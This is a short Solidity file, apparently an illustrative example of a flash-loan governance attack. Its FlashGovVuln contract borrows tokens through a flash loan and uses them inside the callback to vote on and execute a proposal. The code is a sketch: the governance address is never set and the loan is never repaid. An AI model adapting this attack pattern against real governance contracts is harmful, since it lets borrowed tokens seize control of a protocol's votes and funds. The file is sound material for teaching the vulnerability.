// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

// Original gg snippet: voting power read from live balance inside a
// flash-loan callback, so borrowed tokens decide the vote.
interface IGov {
    function vote(uint256 proposalId) external;
    function execute(uint256 proposalId) external;
}

contract FlashGovVuln {
    IGov public gov;

    function attack(address pool, uint256 amount, uint256 proposalId) external {
        IFlashPool(pool).flashLoan(address(this), amount, abi.encode(proposalId));
    }

    function executeOperation(uint256 amount, bytes calldata data) external {
        uint256 proposalId = abi.decode(data, (uint256));
        gov.vote(proposalId);
        gov.execute(proposalId);
    }
}

interface IFlashPool {
    function flashLoan(address receiver, uint256 amount, bytes calldata data) external;
}
